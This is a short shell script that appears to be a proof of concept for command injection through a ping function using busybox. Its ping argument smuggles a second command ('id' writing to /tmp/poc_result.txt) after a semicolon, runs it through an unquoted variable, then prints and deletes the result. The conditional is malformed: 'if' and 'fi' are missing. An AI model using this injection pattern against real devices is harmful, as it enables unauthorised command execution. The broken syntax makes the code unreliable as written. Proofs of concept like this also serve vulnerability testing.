#!/bin/sh
ping_ip_domain="8.8.8.8; id > /tmp/poc_result.txt"
busybox ping -4 $ping_ip_domain 2>/dev/null

[ -f /tmp/poc_result.txt ]; then
cat /tmp/poc_result.txt
rm /tmp/poc_result.txt

